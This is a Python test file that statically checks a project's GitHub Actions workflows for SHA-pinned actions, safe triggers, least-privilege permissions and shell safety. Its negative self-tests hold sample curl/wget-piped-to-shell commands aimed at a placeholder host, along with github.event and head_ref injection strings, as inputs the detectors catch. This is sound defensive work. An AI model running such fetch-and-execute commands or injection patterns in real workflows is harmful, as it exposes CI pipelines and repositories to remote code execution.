"""G1-5 + F-17: static checks on `.github/workflows/*` (stdlib-only line scan; PyYAML is deliberately not a dependency).

The scanner understands just enough block-style YAML for GitHub workflows: top-level keys, nested mappings by indent,
`[a, b]` / `{k: v}` flow values, `- item` lists, and `run:` block scalars. YAML comments are taken to start at a `#`
at line start or after whitespace (the workflows here never put `#` inside a quoted string).

Each checker takes workflow text and returns a list of problems, so the same functions are run on the real files and on
synthetic bad snippets (negative self-tests at the bottom), which proves a reintroduced `@v4`, `pull_request_target`,
uppercase SHA, `write-all`, or a second write job is caught. Whether a pinned SHA really is the tag's commit is not
checked here (that needs the network; G1-3/F-17 resolve them with `gh api`).
"""

from __future__ import annotations

import re
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
WF_DIR = ROOT / ".github" / "workflows"
CI = WF_DIR / "ci.yml"
DESKTOP = WF_DIR / "desktop.yml"


def workflow_files() -> list[Path]:
    return sorted(p for p in WF_DIR.glob("*") if p.suffix in (".yml", ".yaml"))


# ---------------------------------------------------------------- minimal YAML line scanner

_COMMENT = re.compile(r"(?:^|\s)#.*$")
_KEY = re.compile(r"""^(\s*)(["']?)([A-Za-z0-9_.-]+)\2\s*:(?:\s+(.*)|\s*)$""")


def strip_comment(line: str) -> str:
    return _COMMENT.sub("", line).rstrip()


def indent(line: str) -> int:
    return len(line) - len(line.lstrip(" "))


def top_level(text: str, key: str) -> tuple[str, list[str]] | None:
    """(inline value, comment-stripped non-blank child lines) of a top-level key, or None if absent."""
    lines = text.splitlines()
    pat = re.compile(r"""^["']?""" + re.escape(key) + r"""["']?\s*:(.*)$""")
    for i, raw in enumerate(lines):
        m = pat.match(strip_comment(raw))
        if not m:
            continue
        body = []
        for raw2 in lines[i + 1:]:
            line = strip_comment(raw2)
            if not line.strip():
                continue
            if indent(line) == 0:
                break
            body.append(line)
        return m.group(1).strip(), body
    return None


def mapping(body: list[str]) -> dict[str, tuple[str, list[str]]]:
    """Keys at the first indent level of `body` -> (inline value, deeper lines). List items at that level are skipped."""
    out: dict[str, tuple[str, list[str]]] = {}
    if not body:
        return out
    base = indent(body[0])
    cur: str | None = None
    for line in body:
        ind = indent(line)
        if ind < base:
            break
        if ind == base:
            m = _KEY.match(line)
            cur = m.group(3) if m else None
            if cur is not None:
                out[cur] = ((m.group(4) or "").strip(), [])
            continue
        if cur is not None:
            out[cur][1].append(line)
    return out


def flow_map(inline: str) -> dict[str, str]:
    return dict(re.findall(r"([A-Za-z0-9_-]+)\s*:\s*([A-Za-z0-9_.*-]*)", inline))


def list_items(inline: str, sub: list[str]) -> list[str]:
    if inline.startswith("["):
        return [x.strip().strip("'\"") for x in inline.strip("[]").split(",") if x.strip()]
    if inline:
        return [inline.strip("'\"")]
    return [ln.strip()[1:].strip().strip("'\"") for ln in sub if ln.strip().startswith("-")]


def triggers(text: str) -> dict[str, tuple[str, list[str]]]:
    tl = top_level(text, "on")
    if tl is None:
        return {}
    inline, body = tl
    if inline:
        return {name: ("", []) for name in list_items(inline, [])}
    return mapping(body)


def jobs_of(text: str) -> dict[str, tuple[str, list[str]]]:
    tl = top_level(text, "jobs")
    return mapping(tl[1]) if tl else {}


def perms(inline: str, sub: list[str]) -> dict[str, str] | str:
    """A `permissions:` value as a dict, or the scalar (e.g. 'write-all') if it is not a mapping."""
    if inline:
        return flow_map(inline) if inline.startswith("{") else inline
    return {k: v for k, (v, _) in mapping(sub).items()}


def job_perms(text: str, job: str) -> dict[str, str] | str | None:
    jm = mapping(jobs_of(text)[job][1])
    return perms(*jm["permissions"]) if "permissions" in jm else None


_RUN = re.compile(r"^(\s*)(-\s+)?run\s*:\s*(.*)$")


def run_lines(text: str) -> list[str]:
    """Every line that is part of a `run:` value (inline, block scalar, or continuation)."""
    lines = text.splitlines()
    out: list[str] = []
    i = 0
    while i < len(lines):
        m = _RUN.match(lines[i])
        i += 1
        if not m:
            continue
        key_indent = len(m.group(1)) + len(m.group(2) or "")
        out.append(m.group(3))
        while i < len(lines) and (not lines[i].strip() or indent(lines[i]) > key_indent):
            out.append(lines[i])
            i += 1
    return out


# ---------------------------------------------------------------- checkers (text -> problems)

_USES = re.compile(r"""^\s*(?:-\s+)?["']?uses["']?\s*:\s*(.*)$""")
_USES_VAL = re.compile(r"""^(["']?)([^\s"'#]+)\1(?:\s+#\s*(.*?))?\s*$""")
_SHA = re.compile(r"[0-9a-f]{40}")
_VERSION_COMMENT = re.compile(r"v\d+\.\d+\.\d+")
_ACTION = re.compile(r"[A-Za-z0-9_.-]+/[A-Za-z0-9_./-]+")
_DOCKER_DIGEST = re.compile(r"docker://[^@\s]+@sha256:[0-9a-f]{64}")


def uses_refs(text: str) -> list[tuple[int, str, str | None]]:
    """(line number, ref, comment) per `uses:`; ref is '' if the value could not be parsed."""
    out = []
    for n, raw in enumerate(text.splitlines(), 1):
        m = _USES.match(raw)
        if not m:
            continue
        v = _USES_VAL.match(m.group(1))
        out.append((n, v.group(2), v.group(3)) if v else (n, "", None))
    return out


def uses_problems(text: str) -> list[str]:
    p = []
    for n, ref, comment in uses_refs(text):
        if not ref:
            p.append(f"line {n}: unparseable uses: value")
        elif ref.startswith("./"):
            continue
        elif ref.startswith("docker://"):
            if not _DOCKER_DIGEST.fullmatch(ref):
                p.append(f"line {n}: docker image {ref!r} not pinned by @sha256 digest")
        else:
            action, _, sha = ref.partition("@")
            if not _ACTION.fullmatch(action):
                p.append(f"line {n}: {action!r} is not owner/repo")
            if not _SHA.fullmatch(sha):
                why = "uppercase hex (GitHub SHAs are lowercase)" if re.fullmatch(r"[0-9a-fA-F]{40}", sha) else "not a 40-hex commit SHA"
                p.append(f"line {n}: {ref!r}: ref {sha!r} is {why}")
            if comment is None or not _VERSION_COMMENT.fullmatch(comment):
                p.append(f"line {n}: {ref!r}: missing '# vX.Y.Z' comment (got {comment!r})")
    return p


def pin_consistency_problems(texts: list[str]) -> list[str]:
    """The same action at the same version comment must be pinned to the same SHA everywhere."""
    seen: dict[tuple[str, str], set[str]] = {}
    for text in texts:
        for _, ref, comment in uses_refs(text):
            if "@" in ref and not ref.startswith(("./", "docker://")):
                action, _, sha = ref.partition("@")
                seen.setdefault((action, comment or ""), set()).add(sha)
    return [f"{a} {c}: pinned to {sorted(s)}" for (a, c), s in seen.items() if len(s) > 1]


def trigger_problems(text: str) -> list[str]:
    p = [f"line {n}: pull_request_target" for n, ln in enumerate(text.splitlines(), 1) if "pull_request_target" in ln]
    trig = triggers(text)
    if not trig:
        p.append("no `on:` triggers found")
    if "push" in trig:
        inline, sub = trig["push"]
        keys = set(flow_map(inline)) if inline.startswith("{") else set(mapping(sub))
        if keys & {"tags", "tags-ignore"}:
            p.append("push trigger filters on tags")
        elif not keys & {"branches", "branches-ignore"}:
            p.append("push trigger has no branch filter, so it also fires on tag pushes")
    return p


def permission_problems(text: str, write_jobs: tuple[str, ...] = ()) -> list[str]:
    p = [f"line {n}: write-all" for n, ln in enumerate(text.splitlines(), 1) if re.search(r"\bwrite-all\b", strip_comment(ln))]
    tl = top_level(text, "permissions")
    if tl is None:
        p.append("no top-level permissions")
    else:
        top = perms(*tl)
        if not isinstance(top, dict) or "write" in top.values():
            p.append(f"top-level permissions {top!r} are not read-only")
    jobs = jobs_of(text)
    if not jobs:
        p.append("no jobs found")
    for name in jobs:
        jp = job_perms(text, name)
        if jp is None:
            p.append(f"job {name}: no permissions key")
        elif not isinstance(jp, dict):
            p.append(f"job {name}: permissions {jp!r} is not a mapping")
        else:
            writes = sorted(k for k, v in jp.items() if v == "write")
            if writes and name not in write_jobs:
                p.append(f"job {name}: write permission {writes}")
    return p


_PIPE_SHELL = re.compile(r"\b(?:curl|wget)\b[^|\n]*\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b|\b(?:ba)?sh\s+<\(\s*(?:curl|wget)\b")
_INJECT = re.compile(r"\$\{\{\s*github\.(?:event\b|head_ref\b)")


def shell_problems(text: str) -> list[str]:
    p = [f"line {n}: download piped to a shell" for n, ln in enumerate(text.splitlines(), 1)
         if _PIPE_SHELL.search(strip_comment(ln))]
    p += [f"github.event/head_ref expression in run: {ln.strip()!r}" for ln in run_lines(text) if _INJECT.search(ln)]
    return p


def secret_refs(text: str) -> list[str]:
    return [f"line {n}: {ln.strip()}" for n, ln in enumerate(text.splitlines(), 1) if re.search(r"\bsecrets\s*(?:\.|\[)", ln)]


# ---------------------------------------------------------------- real workflow files

def _id(p: Path) -> str:
    return p.name


@pytest.fixture(scope="module")
def ci() -> str:
    return CI.read_text(encoding="utf-8")


@pytest.fixture(scope="module")
def desktop() -> str:
    return DESKTOP.read_text(encoding="utf-8")


def test_expected_workflow_set():
    names = {p.name for p in workflow_files()}
    assert {"ci.yml", "desktop.yml"} <= names, names
    assert not (WF_DIR / "site.yml").exists() and not (WF_DIR / "site.yaml").exists()


@pytest.mark.parametrize("path", workflow_files(), ids=_id)
def test_every_uses_is_sha_pinned_with_version_comment(path):
    text = path.read_text(encoding="utf-8")
    assert uses_refs(text), f"{path.name}: no uses: lines found (scanner broken?)"
    assert uses_problems(text) == []


def test_same_action_version_same_sha_across_workflows():
    assert pin_consistency_problems([p.read_text(encoding="utf-8") for p in workflow_files()]) == []


@pytest.mark.parametrize("path", workflow_files(), ids=_id)
def test_triggers_safe(path):
    assert trigger_problems(path.read_text(encoding="utf-8")) == []


@pytest.mark.parametrize("path", workflow_files(), ids=_id)
def test_permissions_least_privilege(path):
    text = path.read_text(encoding="utf-8")
    assert permission_problems(text, write_jobs=("release",) if path.name == "desktop.yml" else ()) == []


@pytest.mark.parametrize("path", workflow_files(), ids=_id)
def test_no_pipe_to_shell_or_event_injection(path):
    assert shell_problems(path.read_text(encoding="utf-8")) == []


def test_scanner_sees_run_blocks(desktop):
    # guard against the injection check passing vacuously
    assert any("electron-builder" in ln for ln in run_lines(desktop))
    assert any("pytest" in ln for ln in run_lines(desktop))


def test_ci_triggers_only_push_and_pr_on_master(ci):
    trig = triggers(ci)
    assert set(trig) == {"push", "pull_request"}
    for name, (inline, sub) in trig.items():
        m = mapping(sub)
        assert set(m) == {"branches"}, (name, set(m))
        assert list_items(*m["branches"]) == ["master"], name


def test_ci_top_level_permissions_contents_read(ci):
    tl = top_level(ci, "permissions")
    assert tl is not None and perms(*tl) == {"contents": "read"}


def test_ci_jobs_and_job_permissions(ci):
    jobs = jobs_of(ci)
    assert {"python", "web"} <= set(jobs), set(jobs)
    for name in jobs:
        assert job_perms(ci, name) == {"contents": "read"}, name


def test_ci_no_secrets(ci):
    assert secret_refs(ci) == []


def test_ci_concurrency_cancels_in_progress(ci):
    tl = top_level(ci, "concurrency")
    assert tl is not None
    m = mapping(tl[1])
    assert m.get("cancel-in-progress", ("",))[0] == "true" and m.get("group", ("",))[0]


def test_ci_job_commands_mirror_handoff(ci):
    runs = "\n".join(run_lines(ci))
    for cmd in ("python -m pip install -r requirements.txt", "python -m pytest -q tests", "npm ci --prefix web-next",
                "npx --prefix web-next tsc --noEmit -p web-next", "npm run lint --prefix web-next",
                "npm run build --prefix web-next"):
        assert cmd in runs, cmd


def test_desktop_dispatch_only(desktop):
    assert set(triggers(desktop)) == {"workflow_dispatch"}


def test_desktop_only_release_writes_contents(desktop):
    tl = top_level(desktop, "permissions")
    assert tl is not None and perms(*tl) == {"contents": "read"}
    jobs = jobs_of(desktop)
    assert "release" in jobs
    for name in jobs:
        expected = {"contents": "write"} if name == "release" else {"contents": "read"}
        assert job_perms(desktop, name) == expected, name


def test_desktop_release_gated_on_v_tag_ref(desktop):
    m = mapping(jobs_of(desktop)["release"][1])
    assert "startsWith(github.ref, 'refs/tags/v')" in m.get("if", ("",))[0]


# ---------------------------------------------------------------- negative self-tests (synthetic snippets)

SHA = "0123456789abcdef0123456789abcdef01234567"
DIGEST = "ab" * 32

GOOD = f"""name: t
on:
  push:
    branches: [master]
  pull_request:
    branches: [master]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@{SHA} # v4.4.0
      - uses: ./local-action
      - name: title via env is safe
        env:
          TITLE: ${{{{ github.event.pull_request.title }}}}
        run: |
          echo "$TITLE"
          curl -fsSL https://example.invalid/x -o x
  release:
    runs-on: ubuntu-latest
    permissions:
      contents: write # publish
    steps:
      - uses: docker://alpine@sha256:{DIGEST}
"""


def all_problems(text: str) -> list[str]:
    return uses_problems(text) + trigger_problems(text) + permission_problems(text, ("release",)) + shell_problems(text)


def test_good_snippet_is_clean():
    assert all_problems(GOOD) == []


@pytest.mark.parametrize("bad, needle", [
    (f"actions/checkout@{SHA} # v4.4.0", "actions/checkout@v4"),                      # reintroduced tag pin
    (f"actions/checkout@{SHA} # v4.4.0", "actions/checkout@v4 # v4.4.0"),
    (f"actions/checkout@{SHA} # v4.4.0", f"actions/checkout@{SHA.upper()} # v4.4.0"),  # uppercase SHA
    (f"actions/checkout@{SHA} # v4.4.0", f"actions/checkout@{SHA}"),                   # missing comment
    (f"actions/checkout@{SHA} # v4.4.0", f"actions/checkout@{SHA} # v4"),              # not vX.Y.Z
    (f"actions/checkout@{SHA} # v4.4.0", f"actions/checkout@{SHA[:7]} # v4.4.0"),      # short SHA
    (f"actions/checkout@{SHA} # v4.4.0", f"actions/checkout@main # v4.4.0"),
    (f"actions/checkout@{SHA} # v4.4.0", "actions/checkout # v4.4.0"),
    (f"docker://alpine@sha256:{DIGEST}", "docker://alpine:3.20"),                     # docker without digest
    (f"docker://alpine@sha256:{DIGEST}", "docker://alpine"),
])
def test_bad_uses_caught(bad, needle):
    text = GOOD.replace(bad, needle)
    assert text != GOOD
    assert uses_problems(text), needle


def test_reintroduced_v4_in_real_ci_caught(ci):
    text = re.sub(r"actions/checkout@[0-9a-f]{40} # v[\d.]+", "actions/checkout@v4", ci, count=1)
    assert text != ci and uses_problems(text)


@pytest.mark.parametrize("mutate", [
    lambda t: t.replace("  pull_request:\n", "  pull_request_target:\n"),
    lambda t: t.replace("on:\n", "on:\n  pull_request_target:\n"),
    lambda t: t.replace("on:\n  push:\n    branches: [master]\n", "on: [push, pull_request_target]\nx:\n"),
    lambda t: t.replace("    branches: [master]\n  pull_request:", "    tags: ['v*']\n  pull_request:"),
    lambda t: t.replace("    branches: [master]\n  pull_request:", "    branches: [master]\n    tags:\n      - 'v*'\n  pull_request:"),
    lambda t: t.replace("  push:\n    branches: [master]\n", "  push: {tags: ['v*']}\n"),
    lambda t: t.replace("  push:\n    branches: [master]\n", "  push:\n"),                  # bare push fires on tags
    lambda t: t.replace("on:\n  push:\n    branches: [master]\n  pull_request:\n    branches: [master]\n", "on: push\n"),
], ids=["pr_target_replace", "pr_target_added", "pr_target_flow", "push_tags_flow", "push_tags_list", "push_flow_map",
        "bare_push", "on_push_scalar"])
def test_bad_triggers_caught(mutate):
    text = mutate(GOOD)
    assert text != GOOD
    assert trigger_problems(text)


def test_pull_request_target_in_real_ci_caught(ci):
    text = ci.replace("  pull_request:", "  pull_request_target:", 1)
    assert text != ci and trigger_problems(text)


@pytest.mark.parametrize("mutate", [
    lambda t: t.replace("permissions:\n  contents: read\njobs:", "permissions: write-all\njobs:"),
    lambda t: t.replace("permissions:\n      contents: read\n", "permissions: write-all\n"),
    lambda t: t.replace("permissions:\n      contents: read\n", "permissions:\n      contents: write\n"),   # 2nd write job
    lambda t: t.replace("permissions:\n      contents: read\n", "permissions:\n      contents: read\n      packages: write\n"),
    lambda t: t.replace("permissions:\n      contents: read\n", "permissions: {contents: write}\n"),
    lambda t: t.replace("    permissions:\n      contents: read\n", ""),                              # job without key
    lambda t: t.replace("permissions:\n  contents: read\njobs:", "jobs:"),                             # no top-level
    lambda t: t.replace("permissions:\n  contents: read\njobs:", "permissions:\n  contents: write\njobs:"),
], ids=["top_write_all", "job_write_all", "second_contents_write", "packages_write", "flow_write", "job_no_perms",
        "no_top_level", "top_level_write"])
def test_bad_permissions_caught(mutate):
    text = mutate(GOOD)
    assert text != GOOD
    assert permission_problems(text, ("release",))


def test_second_write_job_in_real_desktop_caught(desktop):
    text = desktop.replace("    permissions:\n      contents: read\n", "    permissions:\n      contents: write\n", 1)
    assert text != desktop and permission_problems(text, ("release",))


def test_write_all_in_real_desktop_caught(desktop):
    text = desktop.replace("permissions:\n  contents: read\n", "permissions: write-all\n", 1)
    assert text != desktop and permission_problems(text, ("release",))


@pytest.mark.parametrize("line", [
    "curl -fsSL https://example.invalid/i.sh | sh",
    "curl -fsSL https://example.invalid/i.sh | bash",
    "wget -qO- https://example.invalid/i.sh | sudo bash",
    "bash <(curl -fsSL https://example.invalid/i.sh)",
    'echo "${{ github.event.pull_request.title }}"',
    "git checkout ${{ github.head_ref }}",
])
def test_bad_run_lines_caught(line):
    text = GOOD.replace('echo "$TITLE"', line)
    assert text != GOOD
    assert shell_problems(text), line


def test_injection_in_inline_run_caught():
    text = GOOD.replace("      - uses: ./local-action\n",
                        "      - uses: ./local-action\n      - run: echo ${{ github.event.issue.body }}\n")
    assert shell_problems(text)


def test_secret_ref_caught():
    assert secret_refs("    env:\n      T: ${{ secrets.NPM_TOKEN }}\n")
    assert secret_refs("    env:\n      T: ${{ secrets['NPM_TOKEN'] }}\n")
    assert secret_refs(GOOD) == []
